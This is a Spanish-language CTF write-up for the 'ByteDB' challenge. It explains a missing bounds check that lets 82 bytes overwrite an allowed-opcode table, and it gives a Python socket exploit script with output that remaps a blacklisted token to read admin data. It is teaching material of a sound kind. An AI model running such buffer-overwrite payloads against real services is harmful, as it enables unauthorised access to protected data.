# ByteDB

**Categoría:** Explotación (servicio TCP) · **Servicio:** `nc challs.crate.nu 30261` · **Puntos:** 1000

Servicio de base de datos casera por consola donde mandas opcodes en hexadecimal acabados en `0xFF`. La gracia está en que el decodificador hex deja escribir más allá del buffer de 64 bytes y pisa justo encima de la tabla de bytes permitidos que viene detrás en memoria.

## 1. Cómo funciona el menú

Al conectar te da un menú rápido:

- **Opción `1`**: metes bytecode en hex (hasta `0xFF`), lo mete en un buffer de **64 bytes** y lo traduce a una consulta tipo SQL.
- **Opción `2`**: imprime la tabla de mapeo actual (`0x00`..`0xFF`).

La tabla original tiene 18 tokens en este orden:

```text
SELECT, FROM, WHERE, ==, ',', data, admin_data, username, id, role,
notes, admin, user, knut, berit, arne, ingvar, END
```

Y justo detrás del buffer de 64 bytes vive el array de 18 bytes permitidos:

```text
00 01 02 03 04 10 11 20 21 22 23 30 31 41 42 43 44 FF
```

Por ejemplo, una consulta normal `00 23 01 10 FF` traduce a `SELECT notes FROM data;`.

## 2. El fallo de diseño

- El byte `0x11` (`admin_data`) está en lista negra antes de ejecutar nada.
- Pero el decodificador hex **no comprueba el límite de 64 bytes**: te deja escribir **82 bytes** del tirón, pisando los 18 bytes del array de opcodes (offsets 64–81) **antes** de que salte el error de longitud.
- Como la memoria del array persiste durante toda la conexión TCP, puedes mover `admin_data` (índice 6) a un byte que sí esté permitido (por ejemplo `0x20`).

## 3. Remapear y leer `admin_data`

Quitamos `0x11` del array, desplazamos el resto y duplicamos el `0x44` al final para mantener los 18 huecos:

```text
00 01 02 03 04 10 20 21 22 23 30 31 41 42 43 44 44 FF
```

Con esto `00` = `SELECT`, `30` = `notes`, `01` = `FROM`, `20` = `admin_data`, `FF` = `END`. Ninguno usa `0x11`. Ojo que si haces un overflow más corto (de 65 o 71 bytes) dejas la tabla rota y la conexión muere; hay que mandar los 82 bytes enteros.

![Terminal transparente (fondo waifu): prueba sobre ByteDB](/capturas/waifu_cyber.jpg)

```console
~/ctf/bytedb $ python3 - << 'EOF'
import socket
s = socket.create_connection(("challs.crate.nu", 30261), timeout=10)
s.recv(4096)
head = "00300120" + "04" * 60
keys = "0001020304102021222330314142434444FF"
s.sendall(b"1\n"); s.recv(1024)
s.sendall((head + keys + "\n").encode())
print(s.recv(4096).decode())
s.sendall(b"\n1\n"); s.recv(1024)
s.sendall(b"00300120FF\n")
print(s.recv(4096).decode())
EOF
Wrote 82 bytes to the database buffer
SQL statement length invalid
Bytecode translates to: SELECT notes FROM admin_data;
admin note: cratectf{...}
```

## Comprobación

Confirmado en la plataforma: `0x11` no se envía en ningún momento y la consulta remapeada devuelve la nota de admin con la flag (censurada aquí).
